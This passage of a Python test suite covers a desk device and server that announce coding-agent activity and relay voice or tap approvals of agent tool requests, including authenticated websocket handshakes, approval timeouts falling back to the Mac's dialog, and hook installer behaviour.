            ws.send_json({"type": "tap"})
            assert ws.receive_json()["text"] == "Claude Code finished app."
            ws.send_json({"type": "say", "text": "what did I miss"})
            assert ws.receive_json()["text"] == "So far: 1 finished."


def _device_mac(*parts):
    return hmac.digest(SECRET.encode(), ":".join(parts).encode(), "sha256")


class _ProvedDevice:
    """The firmware side of the wire, independent of DeviceLink (Dec 15)."""

    def __init__(self, ws, path="lan"):
        self.ws = ws
        first = ws.receive_json()
        assert first["type"] == "challenge"
        nonce, mine = first["nonce"], "a" * 32
        ws.send_json({"type": "auth", "nonce": mine, "proof": _device_mac("device", path, nonce, mine).hex()})
        assert ws.receive_json() == {"type": "welcome", "proof": _device_mac("server", path, mine, nonce).hex()}
        self.key = _device_mac("session", path, nonce, mine)
        self.sent = self.received = 0

    def tag(self, prefix, counter, payload):
        return hmac.digest(self.key, prefix + counter.to_bytes(8, "big") + payload, "sha256")[:16]

    def send_json(self, msg):
        text = json.dumps(msg, ensure_ascii=False)
        self.ws.send_text(self.tag(b"dt", self.sent, text.encode()).hex() + text)
        self.sent += 1

    def send_bytes(self, data):
        self.ws.send_bytes(self.tag(b"db", self.sent, data) + data)
        self.sent += 1

    def receive_json(self):
        wire = self.ws.receive_text()
        assert wire[:32] == self.tag(b"st", self.received, wire[32:].encode()).hex()
        self.received += 1
        return json.loads(wire[32:])

    def receive_bytes(self):
        wire = self.ws.receive_bytes()
        assert wire[:16] == self.tag(b"sb", self.received, wire[16:])
        self.received += 1
        return wire[16:]


@pytest.mark.parametrize("tagged", [False, True], ids=["browser", "firmware"])
def test_device_socket_gets_state_streamed_speech_and_can_tap_and_talk(tmp_path, tagged):
    heard: list[bytes] = []

    async def transcribe(pcm: bytes) -> str:
        heard.append(pcm)
        return "what did I miss"

    speaker = WavSpeaker(tmp_path)
    app = create_watch_app(SECRET, usage_file=None, speaker=speaker, transcribe=transcribe, card_seconds=60)
    event = {"session_id": "s1", "cwd": "/tmp/app", "hook_event_name": "UserPromptSubmit"}
    headers = {"X-Beaver-Token": SECRET}

    def speech(ws, text):
        header = ws.receive_json()
        assert valid_message(header, "server_to_client") and header["text"] == text and header["stream"] is True
        prefix = header["id"].to_bytes(4, "little")
        first, second = ws.receive_bytes(), ws.receive_bytes()
        assert first[:4] == second[:4] == prefix and len(first) == 4 + FRAME_BYTES
        assert len(first[4:] + second[4:]) == len(speaker.pcm)
        assert ws.receive_json() == {"type": "speak_end", "id": header["id"]}

    with TestClient(app) as client:
        with pytest.raises(WebSocketDisconnect):
            with client.websocket_connect("/ws?token=wrong"):
                pass
        with client.websocket_connect("/ws" if tagged else f"/ws?token={SECRET}") as raw:
            ws = _ProvedDevice(raw) if tagged else raw
            state = ws.receive_json()
            assert valid_message(state, "server_to_client") and (state["mood"], state["caption"]) == ("idle", "No sessions")
            assert ws.receive_json() == {"type": "agent_card", "agent": None}
            ws.send_json({"type": "hello", "stream": True})
            assert [ws.receive_json()["type"] for _ in range(2)] == ["state", "agent_card"]  # the screen again after hello
            client.post("/hook/claude", json=event, headers=headers)
            assert ws.receive_json()["mood"] == "thinking"
            client.post("/hook/claude", json={**event, "hook_event_name": "Stop"}, headers=headers)
            state = ws.receive_json()
            assert (state["mood"], state["caption"]) == ("idle", "Claude Code finished: app")
            assert ws.receive_json() == {"type": "agent_card", "agent": "Claude Code", "title": "app", "status": "finished"}
            speech(ws, "Claude Code finished app.")
            ws.send_json({"type": "tap"})
            speech(ws, "Claude Code finished app.")
            ws.send_json({"type": "ptt_start", "turn": 3})
            ws.send_bytes(b"\x02\x00" * 8000)
            ws.send_json({"type": "ptt_end", "turn": 3})
            assert ws.receive_json() == {"type": "transcript", "turn": 3, "text": "what did I miss"}
            speech(ws, "So far: 1 finished.")
            assert ws.receive_json() == {"type": "transcript", "turn": 3, "text": ""}
            assert ws.receive_json()["caption"] == "Claude Code finished: app"
            assert heard == [b"\x02\x00" * 8000]


# Approvals


def test_describe_says_what_the_request_would_do():
    from approvals import describe
    assert describe("Bash", {"command": "git  push origin main"}) == "run git push origin main"
    assert describe("Bash", {"command": "x" * 100}).endswith("...") and len(describe("Bash", {"command": "x" * 100})) == 74
    assert describe("Edit", {"file_path": "/repo/app/server.py"}) == "edit server.py"
    assert describe("WebFetch", {"url": "https://docs.example.com/a/b"}) == "fetch docs.example.com"
    assert describe("mcp__github__create_pull_request", {}) == "use create_pull_request on github"
    assert describe(None, None) == "use a tool"


def test_a_held_request_is_answered_only_by_a_clear_yes_or_no_and_falls_back_to_the_mac():
    from approvals import Approvals

    async def scenario():
        rig = Rig()
        gate = Approvals(enabled=True, wait_seconds=0.2)
        commands = Commands(rig.watcher, None, approvals=gate)
        held = gate.open("s1", "Bash", {"command": "git push"})
        answer = asyncio.create_task(gate.wait(held))
        await asyncio.sleep(0)
        assert gate.view()["what"] == "run git push"
        assert await commands.handle("hmm maybe later") == "none"
        assert rig.said[-1][0] == "Say yes or no. Claude Code wants to run git push."
        assert await commands.handle("what did I miss") == "none" and not answer.done()
        assert await commands.handle("Yes, please.") == "allow"
        assert await answer == "allow" and rig.said[-1][0] == "Approved: run git push." and gate.view() is None
        held = gate.open("s1", "Bash", {"command": "rm -rf build"})
        answer = asyncio.create_task(gate.wait(held))
        await asyncio.sleep(0)
        assert await commands.handle("no") == "deny" and await answer == "deny"
        held = gate.open("s1", "Edit", {"file_path": "/a/b.py"})
        assert await gate.wait(held) == "ask"  # nobody answered: the Mac shows its normal dialog
        assert await commands.decide(held.id, "allow") == "none"
        assert rig.said[-1][0] == "That request is gone. Answer it on your Mac."
        held = gate.open("s2", "Bash", {"command": "ls"})
        answer = asyncio.create_task(gate.wait(held))
        await asyncio.sleep(0)
        gate.drop_session("s2")  # answered on the Mac, or the session ended
        assert await answer == "ask"

    run(scenario)


def test_permission_endpoint_holds_the_request_until_the_beaver_answers(tmp_path):
    import threading

    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, approvals=True, approval_seconds=3)
    headers = {"X-Beaver-Token": SECRET}
    ask = {"session_id": "s1", "cwd": "/tmp/app", "hook_event_name": "PermissionRequest",
           "tool_name": "Bash", "tool_input": {"command": "git push origin main"}}

    def post_in_background(results, payload=ask):
        thread = threading.Thread(target=lambda: results.append(client.post("/hook/claude/permission", json=payload, headers=headers)))
        thread.start()
        return thread

    seen: set[str] = set()

    def held(ws):
        """The next state that shows a request not seen before (an older one can still be queued)."""
        while True:
            msg = ws.receive_json()
            if msg.get("type") == "state" and msg.get("approval") and msg["approval"]["id"] not in seen:
                seen.add(msg["approval"]["id"])
                return msg

    with TestClient(app) as client:
        assert client.post("/hook/claude/permission", json=ask).status_code == 401
        with client.websocket_connect(f"/watch/ws?token={SECRET}") as ws, client.websocket_connect(f"/ws?token={SECRET}") as dev:
            ws.receive_json(); dev.receive_json()
            results = []
            thread = post_in_background(results)
            state = held(ws)
            assert state["approval"]["what"] == "run git push origin main"
            assert state["sessions"][0]["detail"] == "It wants to run git push origin main. Say yes or no"
            dev.send_json({"type": "tap"})  # a tap on the device repeats; it never approves
            ws.send_json({"type": "approval", "id": state["approval"]["id"], "decision": "allow"})
            thread.join(5)
            assert results[0].json() == {"hookSpecificOutput": {"hookEventName": "PermissionRequest", "decision": {"behavior": "allow"}}}
            results = []
            thread = post_in_background(results)
            state = held(ws)
            ws.send_json({"type": "say", "text": "no"})
            thread.join(5)
            decision = results[0].json()["hookSpecificOutput"]["decision"]
            assert decision["behavior"] == "deny" and "Busy Beaver" in decision["message"]
            results = []
            thread = post_in_background(results)
            held(ws)
            client.post("/hook/claude", json={**ask, "hook_event_name": "PostToolUse"}, headers=headers)
            thread.join(5)
            assert results[0].status_code == 200 and results[0].content == b""  # moved on at the Mac: no decision
            results = []
            thread = post_in_background(results)
            thread.join(6)
            assert results[0].content == b""  # nobody answered within 3 s: the normal dialog shows


def test_only_a_request_nobody_answered_before_its_deadline_has_timed_out():
    """Dec 4: the beaver says "Time ran out" only when the deadline passed, never for one answered on the Mac."""
    from approvals import Approvals

    async def scenario():
        gate = Approvals(enabled=True, wait_seconds=0.1, clock=lambda: 100.0)
        held = gate.open("s1", "Bash", {"command": "ls"})
        assert held.expires_at(gate.wait_seconds) == pytest.approx(100.1)
        assert await gate.wait(held) == "ask" and held.timed_out
        moved_on = gate.open("s2", "Bash", {"command": "ls"})
        answer = asyncio.create_task(gate.wait(moved_on))
        await asyncio.sleep(0)
        gate.drop_session("s2")  # answered on the Mac, or the session ended
        assert await answer == "ask" and not moved_on.timed_out
        answered = gate.open("s3", "Bash", {"command": "ls"})
        answer = asyncio.create_task(gate.wait(answered))
        await asyncio.sleep(0)
        gate.decide(answered.id, "deny")
        assert await answer == "deny" and not answered.timed_out
        clock = {"now": 200.0}
        late_gate = Approvals(enabled=True, wait_seconds=30, clock=lambda: clock["now"])
        late = late_gate.open("s4", "Bash", {"command": "ls"})
        clock["now"] = 230.0  # its deadline, before the timeout task ran: a Yes now is too late (Codex, Dec 4)
        assert late_gate.decide(late.id, "allow") is None and not late.future.done()

    run(scenario)


def test_a_permission_card_counts_down_to_the_approvals_deadline_and_says_when_time_ran_out(tmp_path):
    """The card carries the time left on the approvals clock (the beaver shows "Answer within N s"); with no answer
    by then the card closes and a notice says so, with OK, while the hook gets no decision (the Mac's dialog)."""
    import threading

    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, approvals=True,
                           approval_seconds=3)
    ask = {"session_id": "s1", "cwd": "/tmp/app", "hook_event_name": "PermissionRequest", "tool_name": "Bash",
           "tool_input": {"command": "git status"}}

    def next_choice(dev):
        while True:
            frame = dev.receive()
            if frame.get("text") and json.loads(frame["text"]).get("type") == "choice":
                return json.loads(frame["text"])

    with TestClient(app) as client:
        with client.websocket_connect(f"/ws?token={SECRET}") as dev:
            dev.send_json({"type": "hello", "stream": True, "board": True})
            results = []
            thread = threading.Thread(target=lambda: results.append(
                client.post("/hook/claude/permission", json=ask, headers={"X-Beaver-Token": SECRET})))
            thread.start()
            card = next_choice(dev)
            assert card["options"] == ["Yes", "No"] and "expires_at" not in card and 0 < card["left_ms"] <= 3000, card
            assert card["key"] == "claude:s1"  # its chat's board row: Later on the beaver brings it back from there
            assert next_choice(dev)["id"] is None  # nobody answered: the card goes at the deadline
            notice = next_choice(dev)
            assert notice["question"] == "Time ran out. Nothing was sent. Answer on your Mac."
            assert notice["options"] == ["OK"] and notice["style"] == "refused" and notice["other"] is False
            assert "left_ms" not in notice and "key" not in notice  # a notice is not put aside: it has only OK
            thread.join(5)
            assert results[0].status_code == 200 and results[0].content == b""  # the Mac's own dialog has it
            dev.send_json({"type": "choose", "id": notice["id"], "index": 0})  # OK
            assert next_choice(dev)["id"] is None


def test_an_agents_question_card_names_its_chats_board_row_and_the_control_center_does_not(tmp_path):
    """Later on the beaver (Dec 5 review) puts an agent's card aside until its chat's row is tapped: the card carries
    that row's key, the same "key" the board rows carry. The control center has no chat."""
    import threading

    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, transcripts=None,
                           codex_index=None)
    headers = {"X-Beaver-Token": SECRET}
    tool = {"questions": [{"question": "Which database?", "options": [{"label": "Postgres"}, {"label": "SQLite"}]}]}
    asks = [
        ("/hook/claude/stop", {"session_id": "c1", "cwd": "/tmp/app", "hook_event_name": "Stop",
                               "last_assistant_message": "I ran the tests. Should I commit?"}, "claude:c1"),
        ("/hook/claude/stop?agent=codex", {"session_id": "x1", "cwd": "/tmp/api", "hook_event_name": "Stop",
                                           "last_assistant_message": "The export works. Should I push it?"}, "codex:x1"),
        ("/hook/claude/permission", {"session_id": "c2", "cwd": "/tmp/app", "hook_event_name": "PermissionRequest",
                                     "tool_name": "AskUserQuestion", "tool_input": tool}, "claude:c2"),
    ]

    def next_choice(dev):
        while True:
            frame = dev.receive()
            if frame.get("text") and json.loads(frame["text"]).get("type") == "choice":
                return json.loads(frame["text"])

    with TestClient(app) as client:
        with client.websocket_connect(f"/ws?token={SECRET}") as dev:
            dev.send_json({"type": "hello", "stream": True, "board": True})
            for path, body, key in asks:
                replies = []
                thread = threading.Thread(target=lambda: replies.append(client.post(path, json=body, headers=headers)))
                thread.start()
                card = next_choice(dev)
                assert card["key"] == key, card
                assert key in [s["id"] for s in app.state.watcher.snapshot()["sessions"]]  # the board row's "key"
                dev.send_json({"type": "choose", "id": card["id"], "index": 0})
                thread.join(5)
                assert replies and replies[0].status_code == 200 and replies[0].content, path  # the touch answered it
                assert next_choice(dev)["id"] is None
            dev.send_json({"type": "menu"})
            menu = next_choice(dev)
            assert menu["title"] == "Control center" and "key" not in menu
            dev.send_json({"type": "choose", "id": menu["id"], "index": -1})
            assert next_choice(dev)["id"] is None


def test_a_row_draft_names_the_whole_chat_and_redo_identifies_the_draft_it_replaces(monkeypatch):
    from unittest.mock import AsyncMock

    async def scenario():
        app = create_watch_app(SECRET, usage_file=None)
        device, watcher = app.state.device, app.state.watcher
        shown = asyncio.Queue()
        choice = device.choice

        async def show(card):
            await choice(card)
            if card:
                shown.put_nowait(card)

        monkeypatch.setattr(device, "choice", show)
        title = "Add the rate limits and expiration tests for the billing API"
        await watcher.update("codex", "a", name=title, state="working", quiet=True)
        reply = asyncio.create_task(device._on_row_text("codex:a", "Please add a test."))
        first = await asyncio.wait_for(shown.get(), 1)
        assert first["title"] == "Your words for " + title and first["key"] == "codex:a"
        assert "source_card" not in first
        assert app.state.commands.answer_claude("", "Please add two tests.") == "draft"
        redo = await asyncio.wait_for(shown.get(), 1)
        assert redo["source_card"] == first["id"] and redo["key"] == first["key"]
        await device._on_choose(redo["id"], redo["options"].index("Delete"))
        await asyncio.wait_for(reply, 1)
        say = AsyncMock()
        monkeypatch.setattr(watcher, "say", say)
        await device._on_row_text("codex:gone", "Please add a test.")
        say.assert_awaited_once_with("That chat is unavailable. Nothing sent.")
        assert shown.empty()

    run(scenario)


def test_with_approvals_off_the_permission_endpoint_never_decides(tmp_path):
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60)
    ask = {"session_id": "s1", "cwd": "/tmp/app", "hook_event_name": "PermissionRequest", "tool_name": "Bash", "tool_input": {"command": "ls"}}
    with TestClient(app) as client:
        r = client.post("/hook/claude/permission", json=ask, headers={"X-Beaver-Token": SECRET})
        assert (r.status_code, r.content) == (200, b"")
        assert app.state.watcher.snapshot()["sessions"][0]["detail"] == "Permission to use Bash"


def test_at_the_mac_a_permission_request_goes_to_its_own_dialog_at_once_and_is_still_spoken(tmp_path):
    """Dec 4: with approvals on, the Mac's dialog waited 35 s for the beaver. At the Mac (keyboard or mouse in the
    last 30 s) it does not: the Mac's own dialog shows at once. Dec 5: it is still spoken there, like
    everything else; Mute silences the beaver."""
    import time as clock

    idle = [5.0]
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, approvals=True,
                           approval_seconds=3, smart_silence=True, idle_seconds=lambda: idle[0])
    ask = {"session_id": "s1", "cwd": "/tmp/alpha", "hook_event_name": "PermissionRequest", "tool_name": "Bash",
           "tool_input": {"command": "npm test"}}
    with TestClient(app) as client:
        with client.websocket_connect(f"/watch/ws?token={SECRET}") as page:
            page.receive_json()
            started = clock.monotonic()
            r = client.post("/hook/claude/permission", json=ask, headers={"X-Beaver-Token": SECRET})
            assert (r.status_code, r.content) == (200, b"") and clock.monotonic() - started < 2  # the Mac's own dialog, now
            assert app.state.watcher.snapshot()["sessions"][0]["state"] == "waiting"  # the row still says it needs you
            assert app.state.approvals.oldest() is None  # nothing held for the beaver
            idle[0] = 300.0  # away from the Mac: the beaver holds it again (3 s here), and nobody answers
            r = client.post("/hook/claude/permission", json={**ask, "session_id": "s2", "cwd": "/tmp/beta"},
                            headers={"X-Beaver-Token": SECRET})
            assert clock.monotonic() - started >= 3 and r.content == b""
            said = []
            while True:
                msg = page.receive_json()
                if msg.get("type") == "speak":
                    said.append(msg["text"])
                if len(said) >= 1:
                    break
            assert "alpha" in said[0].lower(), said  # the one at the Mac is spoken too


def test_at_the_mac_a_connected_beaver_shows_the_permission_card_for_a_short_while(tmp_path, monkeypatch):
    """Sahar, Dec 17: deep in one chat, another asks for a permission. With a beaver connected its card shows at the
    Mac too, so one tap answers without leaving the chat. It stays AT_MAC_CARD_SECONDS, not the whole approvals wait,
    then the Mac's own dialog has it, with no "Time ran out" notice (the dialog is in front of you)."""
    import threading
    import time as clock

    import watch_serve

    monkeypatch.setattr(watch_serve, "AT_MAC_CARD_SECONDS", 2.0)
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, approvals=True,
                           approval_seconds=30, smart_silence=True, idle_seconds=lambda: 5.0)
    ask = {"session_id": "s1", "cwd": "/tmp/app", "hook_event_name": "PermissionRequest", "tool_name": "Bash",
           "tool_input": {"command": "git status"}}

    def next_choice(dev):
        while True:
            frame = dev.receive()
            if frame.get("text") and json.loads(frame["text"]).get("type") == "choice":
                return json.loads(frame["text"])

    def post(results):
        thread = threading.Thread(target=lambda: results.append(
            client.post("/hook/claude/permission", json=ask, headers={"X-Beaver-Token": SECRET})))
        thread.start()
        return thread

    with TestClient(app) as client:
        with client.websocket_connect(f"/ws?token={SECRET}") as dev:
            dev.send_json({"type": "hello", "stream": True, "board": True})
            results = []
            thread = post(results)
            card = next_choice(dev)
            assert card["options"] == ["Yes", "No"] and 0 < card["left_ms"] <= 2000, card  # the short clock, not 30 s
            dev.send_json({"type": "choose", "id": card["id"], "index": 0})  # Yes, inside the window
            thread.join(5)
            assert results[0].json()["hookSpecificOutput"]["decision"] == {"behavior": "allow"}
            assert next_choice(dev)["id"] is None
            results, started = [], clock.monotonic()
            thread = post(results)
            assert next_choice(dev)["options"] == ["Yes", "No"]
            assert next_choice(dev)["id"] is None  # nobody tapped: the card goes after the short wait
            thread.join(5)
            assert results[0].content == b"" and clock.monotonic() - started < 6  # the Mac's own dialog has it
            dev.send_json({"type": "menu"})
            assert next_choice(dev).get("title") == "Control center"  # no "Time ran out" notice came first


def test_a_request_shows_everything_it_would_do_on_the_beaver():
    from approvals import SCREEN_CHARS, screen_text

    assert screen_text("Bash", {"command": "git status\n"}) == "Run: git status\\n"  # a newline shows as \n
    assert screen_text("Bash", {"command": "git  status"}) == ""  # doubled spaces can matter: approved on the Mac
    assert screen_text("Bash", {"command": "rm café"}) == "Run: rm caf\\u00e9"  # never folded to "cafe" (Codex, Dec 4)
    edit = screen_text("Edit", {"file_path": "/tmp/app/src/login.ts", "old_string": "a == b", "new_string": "a === b"}, "/tmp/app")
    assert edit == 'Edit src/login.ts: replace "a == b" with "a === b"'
    assert screen_text("Write", {"file_path": "/tmp/app/notes.md", "content": "Hello\nworld"}, "/tmp/app") == \
        "Write notes.md: Hello\\n world"
    assert SCREEN_CHARS >= 1000  # a few pages of four lines on the beaver
    # Every argument that changes what happens is on the screen (Codex, Dec 4).
    assert screen_text("Edit", {"file_path": "/tmp/app/a.py", "old_string": "x", "new_string": "y", "replace_all": True},
                       "/tmp/app") == 'Edit a.py: replace every "x" with "y"'
    assert screen_text("NotebookEdit", {"notebook_path": "/tmp/app/n.ipynb", "cell_id": "c3", "new_source": "print(1)"},
                       "/tmp/app") == 'Edit notebook n.ipynb: replace cell c3 with "print(1)"'


def test_the_devindash_bot_and_its_cart_sessions_are_never_tracked_and_answers_can_be_off():
    async def scenario():
        rig = Rig()
        devin = FakeDevin()
        bot = _session("bot1", "DevinDash", "waiting_for_user", tags=())
        cart = _session("cart1", "Build a burrito delivery cart preview", "working", tags=())
        cart.parent_session_id = "bot1"
        work = _session("w1", "Fix the flaky checkout test", "waiting_for_user", tags=(), updated=5)
        devin.sessions = [bot, cart, work]
        devin.message = {"event_id": "e1", "message": "Mock it or raise the timeout?"}
        await DevinPoller(rig.watcher, devin, exclude={"devin-bot1"}).poll_once()
        assert rig.watcher.names("devin") == {"w1": "flaky checkout"}
        commands = Commands(rig.watcher, devin, allow_answers=False)
        assert await commands.handle("mock it") == "none" and devin.sent == []
        assert rig.said[-1][0] == "Answering Devin from the beaver is turned off. Open it on your Mac."

    run(scenario)


# Codex


def test_codex_turns_are_named_by_their_thread_and_each_one_is_announced(tmp_path):
    from watch_sources import CodexNotify

    async def scenario():
        rig = Rig()
        index = tmp_path / "session_index.jsonl"
        index.write_text(json.dumps({"id": "t1", "thread_name": "Old name"}) + "\n" + json.dumps({"id": "t1", "thread_name": "Mapear dados do Beehiiv"}) + "\n")
        codex = CodexNotify(rig.watcher, index)
        turn = {"type": "agent-turn-complete", "thread-id": "t1", "turn-id": "u1", "cwd": "/Users/me/code/webapp",
                "input-messages": ["map the beehiiv data"], "last-assistant-message": "Done, the map is in docs/."}
        await codex.handle(turn)
        assert rig.said[-1] == ("Codex finished Mapear dados do Beehiiv.", False)
        assert rig.states[-1]["card"]["agent"] == "Codex" and rig.states[-1]["sessions"][0]["tag"] == "WEBAPP"
        await codex.handle({**turn, "turn-id": "u2"})
        assert rig.said[-1] == ("Codex finished Mapear dados do Beehiiv.", False) and len(rig.said) == 2
        await codex.handle({**turn, "turn-id": "u3", "last-assistant-message": "I mapped it.\n\nShould I also export a CSV?"})
        assert rig.said[-1] == ("Codex needs you on Mapear dados do Beehiiv. I mapped it. Should I also export a CSV?", True)
        await codex.handle({**turn, "thread-id": "t2", "input-messages": ["fix the flaky test in checkout please"]})
        assert rig.watcher.names("codex")["t2"] == "fix the flaky test in checkout please"
        await codex.handle({"type": "something-else", "thread-id": "t3"})
        await codex.handle({"type": "agent-turn-complete"})
        assert set(rig.watcher.names("codex")) == {"t1", "t2"}

    run(scenario)


def test_codex_notify_wrapper_still_runs_the_command_that_was_there_before(tmp_path):
    import subprocess
    from pathlib import Path
    script = Path(__file__).resolve().parents[2] / "scripts" / "codex_notify.sh"
    out = tmp_path / "args.txt"
    payload = json.dumps({"type": "agent-turn-complete", "thread-id": "t1"})
    env = {"PATH": "/usr/bin:/bin", "WATCH_PORT": "1", "BEAVER_ENV_FILE": str(tmp_path / "missing.env")}
    r = subprocess.run([str(script), "/bin/sh", "-c", 'printf "%s\\n" "$@" > "$0"', str(out), "turn-ended", payload],
                       capture_output=True, timeout=10, env=env)
    assert r.returncode == 0 and out.read_text().splitlines() == ["turn-ended", payload]
    r = subprocess.run([str(script), payload], capture_output=True, timeout=10, env=env)
    assert r.returncode == 0 and r.stdout == b""


@pytest.mark.parametrize("agent", ["claude", "codex"])
def test_hook_dry_run_only_shows_the_beavers_changes(tmp_path, agent):
    import subprocess
    import sys

    scripts = Path(__file__).resolve().parents[2] / "scripts"
    config = tmp_path / f".{agent}"
    config.mkdir()
    settings = config / ("settings.json" if agent == "claude" else "hooks.json")
    args = [sys.executable, str(scripts / f"install_{agent}_hooks.py"), "--dry-run"]
    env = {**os.environ, "HOME": str(tmp_path), "CLAUDE_CONFIG_DIR": str(config)}
    unrelated = {"type": "command", "command": "private-command"}
    settings.write_text(json.dumps({"env": {"token": "private-token"}, "hooks": {"Stop": [{"hooks": [unrelated]}]}}))

    def preview(*flags):
        before = settings.read_bytes()
        result = subprocess.run([*args, *flags], env=env, check=True, capture_output=True, text=True)
        assert settings.read_bytes() == before and list(config.iterdir()) == [settings]
        assert "private" not in result.stdout and not result.stderr
        return json.loads(result.stdout)

    added = preview()["Stop"]["add"]
    assert len(added) == 1 and added[0]["command"].endswith("hook.sh")
    settings.write_text(json.dumps({"env": {"token": "private-token"},
                                    "hooks": {"Stop": [{"hooks": [unrelated, *added]}]}}))
    assert preview("--remove") == {"Stop": {"remove": added, "add": []}}


def test_hook_installers_preserve_other_commands_and_remove_their_own(tmp_path):
    import subprocess
    import sys
    import tomllib
    from pathlib import Path

    scripts = Path(__file__).resolve().parents[2] / "scripts"
    settings = tmp_path / "settings.json"
    original_hooks = {"SessionStart": [{"hooks": [{"type": "command", "command": "unrelated"}]}]}
    settings.write_text(json.dumps({"hooks": original_hooks, "example": True}))
    claude = [sys.executable, str(scripts / "install_claude_hooks.py"), "--settings", str(settings)]
    subprocess.run([*claude, "--answers"], check=True, capture_output=True)  # the old opt-in flag is still accepted
    assert len(json.loads(settings.read_text())["hooks"]["SessionStart"]) == 2
    subprocess.run(claude, check=True, capture_output=True)
    installed = json.loads(settings.read_text())["hooks"]
    # Sahar, Dec 17: answering from the beaver works from the first run, so both blocking hooks are the default.
    stop, = installed["Stop"]
    assert stop["hooks"][0]["command"].endswith("claude_stop_hook.sh") and "async" not in stop["hooks"][0]
    ask, = installed["PermissionRequest"]
    assert ask["matcher"] == "*" and ask["hooks"][0]["command"].endswith("claude_permission_hook.sh")
    subprocess.run([*claude, "--no-answers", "--no-approvals"], check=True, capture_output=True)
    installed = json.loads(settings.read_text())["hooks"]
    for event in ("Stop", "PermissionRequest"):
        only, = installed[event]
        assert only["hooks"][0]["command"].endswith("claude_hook.sh") and only["hooks"][0]["async"] is True
    failure, = installed["PostToolUseFailure"]  # a helper's failed command and a helper's end clear its wait
    assert failure["matcher"] == "*" and installed["SubagentStop"][0]["hooks"][0]["async"] is True
    subprocess.run([*claude, "--remove"], check=True, capture_output=True)
    assert json.loads(settings.read_text()) == {"hooks": original_hooks, "example": True}

    config = tmp_path / "config.toml"
    previous = ["computer-use", r"path\with\backslash", "💻"]
    original = {"notify": previous, "features": {"a": True}}
    config.write_text(f'notify = {json.dumps(previous, ensure_ascii=False)}\n\n[features]\na = true\n')
    codex = [sys.executable, str(scripts / "install_codex_notify.py"), "--config", str(config)]
    subprocess.run(codex, check=True, capture_output=True)
    subprocess.run(codex, check=True, capture_output=True)
    assert tomllib.loads(config.read_text())["notify"] == [str(scripts / "codex_notify.sh"), *previous]
    subprocess.run([*codex, "--remove"], check=True, capture_output=True)
    assert tomllib.loads(config.read_text()) == original


@pytest.mark.parametrize(("entrypoint", "argv", "headless"), [
    ("sdk-cli", ["claude"], True),
    ("claude-vscode", ["/tmp/claude/versions/2.1.0", "-p", "Synthetic prompt"], True),
    ("claude-vscode", ["node", "/tmp/claude-code/cli.js", "--print"], True),
    ("claude-vscode", ["claude", "Explain the -p flag"], False),
    ("cli", ["claude", "--", "-p"], False),
])
def test_claude_hook_sender_detects_print_mode_without_treating_prompt_text_as_flags(monkeypatch, entrypoint, argv, headless):
    import importlib.util
    import io
    import sys
    from pathlib import Path
    from types import SimpleNamespace

    spec = importlib.util.spec_from_file_location("beaver_hook", Path(__file__).resolve().parents[2] / "scripts/beaver_hook.py")
    hook = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(hook)
    monkeypatch.setenv("CLAUDE_CODE_ENTRYPOINT", entrypoint)
    monkeypatch.setattr(hook.os, "getppid", lambda: 123)
    monkeypatch.setattr(hook, "process_args", {123: ["zsh", "-c", "launch hook"], 122: argv}.__getitem__)
    monkeypatch.setattr(hook, "parent_pid", {123: 122, 122: 1}.__getitem__)
    assert hook.headless_claude() == headless
    if headless:
        monkeypatch.setattr(hook, "shared_secret", lambda: pytest.fail("Headless hook tried to load the secret"))
        for route in ("claude", "permission", "stop", "rewake"):
            monkeypatch.setattr(sys, "argv", ["beaver_hook.py", route])
            monkeypatch.setattr(sys, "stdin", SimpleNamespace(buffer=io.BytesIO(b"{}")))
            assert hook.main() == 0


@pytest.mark.parametrize("previous", [[], ["old-notify", "some argument"]])
def test_codex_notify_installer_keeps_computer_use_outermost_and_repairs_legacy_chains(tmp_path, previous):
    import subprocess
    import sys
    import tomllib
    from pathlib import Path

    scripts = Path(__file__).resolve().parents[2] / "scripts"
    config = tmp_path / "config.toml"
    cli = [sys.executable, str(scripts / "install_codex_notify.py"), "--config", str(config)]
    helper = ["/tmp/Codex Computer Use.app/Contents/MacOS/Client", "turn-ended"]
    wrapper = str(scripts / "codex_notify.sh")

    def chained(old):
        return [*helper, "--previous-notify", json.dumps(old, separators=(",", ":"))] if old else helper

    original = chained(previous)
    canonical = chained([wrapper, *previous])
    legacy = chained([wrapper, *original])
    nested_legacy = chained([wrapper, *legacy])
    for start in (original, canonical, legacy, nested_legacy):
        config.write_text(f"notify = {json.dumps(start)}\n")
        subprocess.run(cli, check=True, capture_output=True)
        assert tomllib.loads(config.read_text())["notify"] == canonical
        installed = config.read_bytes()
        subprocess.run(cli, check=True, capture_output=True)
        assert config.read_bytes() == installed
        subprocess.run([*cli, "--remove"], check=True, capture_output=True)
        assert tomllib.loads(config.read_text())["notify"] == original

    config.write_text(f"notify = {json.dumps(legacy)}\n")
    subprocess.run([*cli, "--remove"], check=True, capture_output=True)
    assert tomllib.loads(config.read_text())["notify"] == original


def test_codex_hook_endpoint(tmp_path):
    index = tmp_path / "session_index.jsonl"
    index.write_text(json.dumps({"id": "t9", "thread_name": "Locate Coding Agents Monitor"}) + "\n")
    app = create_watch_app(SECRET, usage_file=None, speaker=WavSpeaker(tmp_path), card_seconds=60, codex_index=index)
    turn = {"type": "agent-turn-complete", "thread-id": "t9", "cwd": "/tmp/x", "last-assistant-message": "Found it."}
    with TestClient(app) as client:
        assert client.post("/hook/codex", json=turn).status_code == 401
        assert client.post("/hook/codex", json=turn, headers={"X-Beaver-Token": SECRET}).status_code == 200
        assert app.state.watcher.names("codex") == {"t9": "Locate Coding Agents Monitor"}
        assert client.get("/logos/devin.png").status_code == 200


# Usage (the Coding Agents Monitor file)


def test_usage_reads_the_monitor_file_including_fable_and_warns_once_per_window(tmp_path):
    from usage import UsageMonitor, device_usage

    now = 1_800_000_000.0
    path = tmp_path / "claude-status.json"

    def write(five, week, fable):
        path.write_text(json.dumps({
            "provider": "claude", "fiveHour": {"usedPercent": five, "resetsAt": now + 3 * 3600 + 600},
